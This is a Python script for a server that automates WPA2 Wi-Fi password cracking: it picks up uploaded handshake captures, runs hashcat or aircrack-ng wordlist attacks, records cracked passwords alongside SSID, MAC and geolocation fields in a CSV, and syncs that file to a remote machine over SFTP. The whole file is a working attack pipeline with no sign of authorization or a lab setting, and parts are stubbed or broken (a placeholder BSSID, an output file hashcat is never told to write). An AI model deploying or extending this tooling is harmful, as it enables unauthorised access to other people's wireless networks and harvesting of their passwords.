#!/usr/bin/env python3
"""
WPA2 Handshake Processing Server
Single script for monitoring, cracking, and CSV synchronization
"""

import sys
import os
import argparse
import subprocess
import time
import threading
import csv
import shutil
import logging
from pathlib import Path
from datetime import datetime
from typing import Optional, List, Dict, Any, Tuple
from dataclasses import dataclass
import yaml
import paramiko
from paramiko import SSHClient, AutoAddPolicy

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


@dataclass
class CrackingJob:
    """Cracking job information"""
    file_path: Path
    status: str  # queued, running, completed, failed
    wordlist_index: int
    started_at: Optional[datetime] = None
    completed_at: Optional[datetime] = None
    password: Optional[str] = None
    error: Optional[str] = None


class Config:
    """Configuration loader"""
    def __init__(self, config_path: str = "server_config.yaml"):
        with open(config_path, 'r') as f:
            self.data = yaml.safe_load(f)
    
    def get(self, key: str, default=None):
        keys = key.split('.')
        value = self.data
        for k in keys:
            if isinstance(value, dict) and k in value:
                value = value[k]
            else:
                return default
        return value


class FileMonitor:
    """Monitor directory for new files"""
    
    def __init__(self, watch_dir: str, config: Config):
        self.watch_dir = Path(watch_dir)
        self.watch_dir.mkdir(parents=True, exist_ok=True)
        self.config = config
        self.processed_files = set()
        self.poll_interval = config.get('monitoring.poll_interval', 5)
        self.file_complete_check = config.get('monitoring.file_complete_check', 2)
    
    def get_new_files(self) -> List[Path]:
        """Get new .cap files in watch directory"""
        new_files = []
        
        # Find all .cap files
        cap_files = list(self.watch_dir.glob('*.cap'))
        
        for cap_file in cap_files:
            # Skip if already processed
            if str(cap_file) in self.processed_files:
                continue
            
            # Check if file is complete (not being written)
            if self._is_file_complete(cap_file):
                new_files.append(cap_file)
                self.processed_files.add(str(cap_file))
                logger.info(f"New file detected: {cap_file.name}")
        
        return new_files
    
    def _is_file_complete(self, file_path: Path) -> bool:
        """Check if file is complete (not being written)"""
        try:
            # Check if file size is stable
            size1 = file_path.stat().st_size
            time.sleep(self.file_complete_check)
            size2 = file_path.stat().st_size
            
            return size1 == size2 and size1 > 0
        except Exception as e:
            logger.error(f"Error checking file completeness: {e}")
            return False


class HandshakeValidator:
    """Validate handshake files"""
    
    def validate(self, cap_file: Path) -> bool:
        """Validate handshake using cap2hccapx"""
        try:
            hccapx_file = cap_file.with_suffix('.hccapx')
            result = subprocess.run(
                ["cap2hccapx", str(cap_file), str(hccapx_file)],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                timeout=10
            )
            
            if result.returncode == 0 and hccapx_file.exists():
                hccapx_file.unlink()  # Clean up
                return True
            
            return False
            
        except FileNotFoundError:
            logger.warning("cap2hccapx not found - skipping validation")
            return True  # Assume valid if validator not available
        except Exception as e:
            logger.error(f"Validation failed: {e}")
            return False


class PasswordCracker:
    """Password cracker using hashcat or aircrack-ng"""
    
    def __init__(self, config: Config):
        self.config = config
        self.tool = config.get('cracking.tool', 'hashcat')
        self.wordlists = config.get('cracking.wordlists', [])
        self.max_concurrent = config.get('cracking.max_concurrent_jobs', 2)
        self.job_timeout = config.get('cracking.job_timeout', 3600)
        self.max_attempts = config.get('cracking.max_attempts_per_file', 3)
        self.running_jobs = []
        self.job_lock = threading.Lock()
    
    def crack_password(self, cap_file: Path, wordlist_index: int = 0) -> Tuple[bool, Optional[str], Optional[str]]:
        """Crack password from handshake file"""
        if wordlist_index >= len(self.wordlists):
            return False, None, "No more wordlists to try"
        
        wordlist = self.wordlists[wordlist_index]
        if not wordlist.get('enabled', True):
            return self.crack_password(cap_file, wordlist_index + 1)
        
        wordlist_path = Path(wordlist['path'])
        if not wordlist_path.exists():
            logger.warning(f"Wordlist not found: {wordlist_path}")
            return self.crack_password(cap_file, wordlist_index + 1)
        
        try:
            if self.tool == "hashcat":
                return self._crack_hashcat(cap_file, wordlist_path, wordlist['name'])
            elif self.tool == "aircrack-ng":
                return self._crack_aircrack(cap_file, wordlist_path, wordlist['name'])
            else:
                return False, None, f"Unknown tool: {self.tool}"
        except Exception as e:
            logger.error(f"Cracking failed: {e}")
            return False, None, str(e)
    
    def _crack_hashcat(self, cap_file: Path, wordlist_path: Path, wordlist_name: str) -> Tuple[bool, Optional[str], Optional[str]]:
        """Crack using hashcat"""
        try:
            # Convert .cap to .hccapx
            hccapx_file = cap_file.with_suffix('.hccapx')
            result = subprocess.run(
                ["cap2hccapx", str(cap_file), str(hccapx_file)],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                timeout=10
            )
            
            if result.returncode != 0 or not hccapx_file.exists():
                return False, None, "Failed to convert cap to hccapx"
            
            # Run hashcat
            hashcat_binary = self.config.get('cracking.hashcat_binary', '/usr/bin/hashcat')
            mode = self.config.get('cracking.hashcat_mode', 22000)
            optimization = self.config.get('cracking.hashcat_optimization', '-O')
            workload = self.config.get('cracking.hashcat_workload', '2')
            
            cmd = [
                hashcat_binary,
                f"-m{mode}",
                optimization,
                f"-w{workload}",
                str(hccapx_file),
                str(wordlist_path),
                "--quiet",
                "--outfile-format", "2"  # Output format: hash:password
            ]
            
            # Add rules if specified
            rules_file = self.config.get('cracking.rules_file', '')
            if rules_file and Path(rules_file).exists():
                cmd.extend(["-r", rules_file])
            
            output_file = hccapx_file.with_suffix('.out')
            
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE
            )
            
            # Wait for completion or timeout
            try:
                stdout, stderr = process.communicate(timeout=self.job_timeout)
            except subprocess.TimeoutExpired:
                process.kill()
                hccapx_file.unlink()
                return False, None, "Cracking timeout"
            
            # Check if password was found
            if output_file.exists() and output_file.stat().st_size > 0:
                # Read password from output file
                with open(output_file, 'r') as f:
                    line = f.readline().strip()
                    if ':' in line:
                        password = line.split(':', 1)[1]
                        # Clean up
                        hccapx_file.unlink()
                        output_file.unlink()
                        return True, password, wordlist_name
            
            # Clean up
            hccapx_file.unlink()
            if output_file.exists():
                output_file.unlink()
            
            return False, None, wordlist_name
            
        except FileNotFoundError:
            return False, None, "hashcat or cap2hccapx not found"
        except Exception as e:
            return False, None, str(e)
    
    def _crack_aircrack(self, cap_file: Path, wordlist_path: Path, wordlist_name: str) -> Tuple[bool, Optional[str], Optional[str]]:
        """Crack using aircrack-ng"""
        try:
            aircrack_binary = self.config.get('cracking.aircrack_binary', '/usr/bin/aircrack-ng')
            
            cmd = [
                aircrack_binary,
                "-w", str(wordlist_path),
                "-b", self._extract_bssid(cap_file),  # Need BSSID from cap file
                str(cap_file)
            ]
            
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                stdin=subprocess.PIPE,
                text=True
            )
            
            # Send 'q' to quit if password not found quickly
            try:
                stdout, stderr = process.communicate(timeout=self.job_timeout, input='q\n')
            except subprocess.TimeoutExpired:
                process.kill()
                return False, None, "Cracking timeout"
            
            # Parse output for password
            if "KEY FOUND!" in stdout:
                # Extract password from output
                lines = stdout.split('\n')
                for line in lines:
                    if "KEY FOUND!" in line:
                        # Password format: "KEY FOUND! [ password ]"
                        parts = line.split('[')
                        if len(parts) > 1:
                            password = parts[1].split(']')[0].strip()
                            return True, password, wordlist_name
            
            return False, None, wordlist_name
            
        except FileNotFoundError:
            return False, None, "aircrack-ng not found"
        except Exception as e:
            return False, None, str(e)
    
    def _extract_bssid(self, cap_file: Path) -> str:
        """Extract BSSID from cap file (simplified)"""
        # This is a simplified version - in practice, you'd parse the cap file
        # For now, return a placeholder - you'd need to parse the cap file properly
        return "00:00:00:00:00:00"  # Placeholder


class CSVManager:
    """CSV metadata manager"""
    
    def __init__(self, csv_file: str):
        self.csv_file = Path(csv_file)
        self.csv_file.parent.mkdir(parents=True, exist_ok=True)
        self._lock = threading.Lock()
        self._initialize_csv()
    
    def _initialize_csv(self):
        """Initialize CSV file with headers"""
        if not self.csv_file.exists():
            headers = [
                'timestamp', 'ssid', 'bssid', 'channel', 'signal_dbm', 'client_mac',
                'capture_file', 'valid_handshake', 'latitude', 'longitude',
                'geo_source', 'geo_accuracy', 'uploaded', 'upload_status',
                'cracked', 'password', 'cracked_at', 'cracking_tool', 'wordlist_used', 'status'
            ]
            with open(self.csv_file, 'w', newline='') as f:
                writer = csv.writer(f)
                writer.writerow(headers)
    
    def get_all_entries(self) -> List[Dict[str, str]]:
        """Get all CSV entries"""
        entries = []
        if self.csv_file.exists():
            try:
                with open(self.csv_file, 'r') as f:
                    reader = csv.DictReader(f)
                    entries = list(reader)
            except Exception as e:
                logger.error(f"Error reading CSV: {e}")
        return entries
    
    def update_entry(self, capture_file: str, **kwargs):
        """Update CSV entry"""
        with self._lock:
            try:
                # Read all entries
                entries = self.get_all_entries()
                
                # Find and update entry
                updated = False
                for entry in entries:
                    if entry.get('capture_file', '').endswith(Path(capture_file).name):
                        # Update fields
                        for key, value in kwargs.items():
                            entry[key] = str(value)
                        updated = True
                        break
                
                # Write back
                if entries:
                    headers = list(entries[0].keys())
                    with open(self.csv_file, 'w', newline='') as f:
                        writer = csv.DictWriter(f, fieldnames=headers)
                        writer.writeheader()
                        writer.writerows(entries)
                    
                    if updated:
                        logger.info(f"Updated CSV entry for {capture_file}")
                    else:
                        logger.warning(f"Entry not found for {capture_file}")
                
            except Exception as e:
                logger.error(f"Error updating CSV: {e}")
    
    def add_entry(self, **kwargs):
        """Add new entry to CSV"""
        with self._lock:
            try:
                row = [
                    kwargs.get('timestamp', datetime.now().strftime("%Y-%m-%d %H:%M:%S")),
                    kwargs.get('ssid', ''),
                    kwargs.get('bssid', ''),
                    kwargs.get('channel', ''),
                    kwargs.get('signal_dbm', ''),
                    kwargs.get('client_mac', ''),
                    kwargs.get('capture_file', ''),
                    kwargs.get('valid_handshake', False),
                    kwargs.get('latitude', ''),
                    kwargs.get('longitude', ''),
                    kwargs.get('geo_source', ''),
                    kwargs.get('geo_accuracy', ''),
                    kwargs.get('uploaded', False),
                    kwargs.get('upload_status', ''),
                    kwargs.get('cracked', False),
                    kwargs.get('password', ''),
                    kwargs.get('cracked_at', ''),
                    kwargs.get('cracking_tool', ''),
                    kwargs.get('wordlist_used', ''),
                    kwargs.get('status', '')
                ]
                
                with open(self.csv_file, 'a', newline='') as f:
                    writer = csv.writer(f)
                    writer.writerow(row)
                
                logger.info(f"Added CSV entry: {kwargs.get('capture_file', '')}")
                
            except Exception as e:
                logger.error(f"Error adding CSV entry: {e}")
    
    def is_processed(self, capture_file: str) -> bool:
        """Check if file is already processed"""
        entries = self.get_all_entries()
        filename = Path(capture_file).name
        for entry in entries:
            if entry.get('capture_file', '').endswith(filename):
                return True
        return False


class CSVSync:
    """CSV synchronization with client"""
    
    def __init__(self, config: Config, csv_manager: CSVManager):
        self.config = config
        self.csv_manager = csv_manager
        self.sync_enabled = config.get('csv_sync.enabled', True)
        self.sync_interval = config.get('csv_sync.sync_interval', 30)
        self.sync_method = config.get('csv_sync.sync_method', 'sftp')
        self.backup_dir = Path(config.get('csv_sync.backup_dir', './backups'))
        self.backup_dir.mkdir(parents=True, exist_ok=True)
        self.sync_thread = None
        self.running = False
    
    def start(self):
        """Start sync thread"""
        if not self.sync_enabled:
            return
        
        self.running = True
        self.sync_thread = threading.Thread(target=self._sync_worker, daemon=True)
        self.sync_thread.start()
        logger.info("CSV sync started")
    
    def stop(self):
        """Stop sync thread"""
        self.running = False
        if self.sync_thread:
            self.sync_thread.join(timeout=5)
    
    def sync_now(self):
        """Sync immediately"""
        if self.sync_method == "sftp":
            self._sync_sftp()
        elif self.sync_method == "filesystem":
            self._sync_filesystem()
    
    def _sync_worker(self):
        """Sync worker thread"""
        while self.running:
            try:
                self.sync_now()
                time.sleep(self.sync_interval)
            except Exception as e:
                logger.error(f"Sync worker error: {e}")
                time.sleep(self.sync_interval)
    
    def _sync_sftp(self):
        """Sync CSV via SFTP"""
        try:
            sftp_config = self.config.get('csv_sync.sftp', {})
            if not sftp_config:
                return
            
            # Backup CSV before sync
            if self.config.get('csv_sync.backup_enabled', True):
                backup_file = self.backup_dir / f"metadata_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv"
                shutil.copy2(self.csv_manager.csv_file, backup_file)
            
            # Download from client (if exists)
            ssh_client = SSHClient()
            ssh_client.set_missing_host_key_policy(AutoAddPolicy())
            
            key_file = Path(sftp_config.get('key_file', '~/.ssh/id_rsa')).expanduser()
            
            ssh_client.connect(
                hostname=sftp_config.get('host', ''),
                port=sftp_config.get('port', 22),
                username=sftp_config.get('username', ''),
                key_filename=str(key_file) if key_file.exists() else None,
                timeout=30
            )
            
            sftp = ssh_client.open_sftp()
            remote_file = sftp_config.get('remote_metadata_file', '/uploads/metadata.csv')
            
            # Download remote CSV if exists
            try:
                sftp.get(remote_file, str(self.csv_manager.csv_file) + '.remote')
                # Merge CSVs (server takes precedence for server fields)
                self._merge_csvs(self.csv_manager.csv_file, Path(str(self.csv_manager.csv_file) + '.remote'))
                Path(str(self.csv_manager.csv_file) + '.remote').unlink()
            except FileNotFoundError:
                pass  # Remote file doesn't exist yet
            
            # Upload server CSV
            sftp.put(str(self.csv_manager.csv_file), remote_file)
            
            sftp.close()
            ssh_client.close()
            
            logger.info("CSV synced via SFTP")
            
        except Exception as e:
            logger.error(f"SFTP sync failed: {e}")
    
    def _sync_filesystem(self):
        """Sync CSV via shared filesystem"""
        # For shared filesystem, just ensure file is accessible
        # No actual sync needed as both access the same file
        pass
    
    def _merge_csvs(self, server_csv: Path, client_csv: Path):
        """Merge server and client CSVs"""
        # Read both CSVs
        server_entries = self.csv_manager.get_all_entries()
        client_entries = []
        
        if client_csv.exists():
            with open(client_csv, 'r') as f:
                reader = csv.DictReader(f)
                client_entries = list(reader)
        
        # Merge logic: server fields take precedence for server-side fields
        # This is a simplified version - you'd want more sophisticated merging
        merged = {}
        
        for entry in client_entries:
            key = entry.get('capture_file', '')
            merged[key] = entry
        
        for entry in server_entries:
            key = entry.get('capture_file', '')
            if key in merged:
                # Update server fields
                for field in ['cracked', 'password', 'cracked_at', 'cracking_tool', 'wordlist_used']:
                    if entry.get(field):
                        merged[key][field] = entry[field]
            else:
                merged[key] = entry
        
        # Write merged CSV
        if merged:
            headers = list(list(merged.values())[0].keys())
            with open(server_csv, 'w', newline='') as f:
                writer = csv.DictWriter(f, fieldnames=headers)
                writer.writeheader()
                writer.writerows(merged.values())


def main():
    """Main function"""
    parser = argparse.ArgumentParser(description="WPA2 Handshake Processing Server")
    parser.add_argument('--config', default='server_config.yaml', help='Configuration file')
    args = parser.parse_args()
    
    # Load configuration
    config = Config(args.config)
    
    # Setup logging
    log_dir = Path(config.get('paths.logs_dir', './logs'))
    log_dir.mkdir(parents=True, exist_ok=True)
    
    log_file = config.get('logging.file_path', './logs/server.log')
    file_handler = logging.FileHandler(log_file)
    file_handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))
    logger.addHandler(file_handler)
    
    if config.get('logging.console', True):
        console_handler = logging.StreamHandler()
        console_handler.setFormatter(logging.Formatter('%(levelname)s - %(message)s'))
        logger.addHandler(console_handler)
    
    logger.info("Starting WPA2 Handshake Processing Server")
    
    # Create directories
    uploads_dir = Path(config.get('paths.uploads_dir', './uploads'))
    processed_dir = Path(config.get('paths.processed_dir', './processed'))
    cracked_dir = Path(config.get('paths.cracked_dir', './cracked'))
    wordlists_dir = Path(config.get('paths.wordlists_dir', './wordlists'))
    
    uploads_dir.mkdir(parents=True, exist_ok=True)
    processed_dir.mkdir(parents=True, exist_ok=True)
    cracked_dir.mkdir(parents=True, exist_ok=True)
    wordlists_dir.mkdir(parents=True, exist_ok=True)
    
    # Initialize components
    file_monitor = FileMonitor(str(uploads_dir), config)
    validator = HandshakeValidator()
    cracker = PasswordCracker(config)
    csv_manager = CSVManager(config.get('csv_sync.metadata_file', './metadata.csv'))
    csv_sync = CSVSync(config, csv_manager)
    
    # Start CSV sync
    csv_sync.start()
    
    # Job queue
    job_queue = []
    job_lock = threading.Lock()
    
    try:
        while True:
            # Check for new files
            new_files = file_monitor.get_new_files()
            
            for cap_file in new_files:
                # Check if already processed
                if csv_manager.is_processed(str(cap_file)):
                    logger.info(f"Skipping {cap_file.name} - already processed")
                    continue
                
                # Validate handshake
                logger.info(f"Validating handshake: {cap_file.name}")
                if not validator.validate(cap_file):
                    logger.warning(f"Invalid handshake: {cap_file.name}")
                    # Move to processed
                    shutil.move(str(cap_file), str(processed_dir / cap_file.name))
                    csv_manager.add_entry(
                        capture_file=str(cap_file),
                        valid_handshake=False,
                        status='invalid'
                    )
                    continue
                
                logger.info(f"Valid handshake: {cap_file.name}")
                
                # Add to job queue
                job = CrackingJob(
                    file_path=cap_file,
                    status='queued',
                    wordlist_index=0
                )
                
                with job_lock:
                    job_queue.append(job)
                
                # Add to CSV if not exists
                if not csv_manager.is_processed(str(cap_file)):
                    csv_manager.add_entry(
                        capture_file=str(cap_file),
                        valid_handshake=True,
                        status='queued'
                    )
            
            # Process jobs
            with job_lock:
                active_jobs = [j for j in job_queue if j.status == 'running']
                queued_jobs = [j for j in job_queue if j.status == 'queued']
            
            # Start new jobs if under limit
            while len(active_jobs) < cracker.max_concurrent and queued_jobs:
                job = queued_jobs.pop(0)
                job.status = 'running'
                job.started_at = datetime.now()
                
                # Start cracking in thread
                threading.Thread(
                    target=_process_cracking_job,
                    args=(job, cracker, csv_manager, processed_dir, cracked_dir, config),
                    daemon=True
                ).start()
                
                active_jobs.append(job)
            
            # Sync CSV if file received
            if new_files and config.get('csv_sync.sync_on_file_received', True):
                csv_sync.sync_now()
            
            # Wait before next check
            poll_interval = config.get('monitoring.poll_interval', 5)
            time.sleep(poll_interval)
            
    except KeyboardInterrupt:
        logger.info("Stopping server...")
    finally:
        csv_sync.stop()
        logger.info("Server stopped")


def _process_cracking_job(job: CrackingJob, cracker: PasswordCracker, csv_manager: CSVManager,
                          processed_dir: Path, cracked_dir: Path, config: Config):
    """Process a cracking job"""
    try:
        logger.info(f"Starting cracking job: {job.file_path.name}")
        
        # Try wordlists
        for attempt in range(cracker.max_attempts):
            if job.wordlist_index >= len(cracker.wordlists):
                break
            
            success, password, wordlist_name = cracker.crack_password(job.file_path, job.wordlist_index)
            
            if success and password:
                # Password found!
                job.status = 'completed'
                job.completed_at = datetime.now()
                job.password = password
                
                # Save password
                password_file = cracked_dir / f"{job.file_path.stem}.txt"
                with open(password_file, 'w') as f:
                    f.write(f"SSID: {job.file_path.stem}\n")
                    f.write(f"Password: {password}\n")
                    f.write(f"Wordlist: {wordlist_name}\n")
                    f.write(f"Cracked at: {job.completed_at}\n")
                
                # Update CSV
                csv_manager.update_entry(
                    str(job.file_path),
                    cracked=True,
                    password=password,
                    cracked_at=job.completed_at.strftime("%Y-%m-%d %H:%M:%S"),
                    cracking_tool=config.get('cracking.tool', 'hashcat'),
                    wordlist_used=wordlist_name,
                    status='success'
                )
                
                logger.info(f"Password found for {job.file_path.name}: {password}")
                break
            else:
                # Try next wordlist
                job.wordlist_index += 1
        
        # Move to processed
        if job.status == 'completed':
            shutil.move(str(job.file_path), str(processed_dir / job.file_path.name))
        else:
            job.status = 'failed'
            job.completed_at = datetime.now()
            shutil.move(str(job.file_path), str(processed_dir / job.file_path.name))
            csv_manager.update_entry(
                str(job.file_path),
                cracked=False,
                status='failed'
            )
            logger.warning(f"Failed to crack password for {job.file_path.name}")
    
    except Exception as e:
        logger.error(f"Error processing job: {e}")
        job.status = 'failed'
        job.error = str(e)


if __name__ == '__main__':
    main()



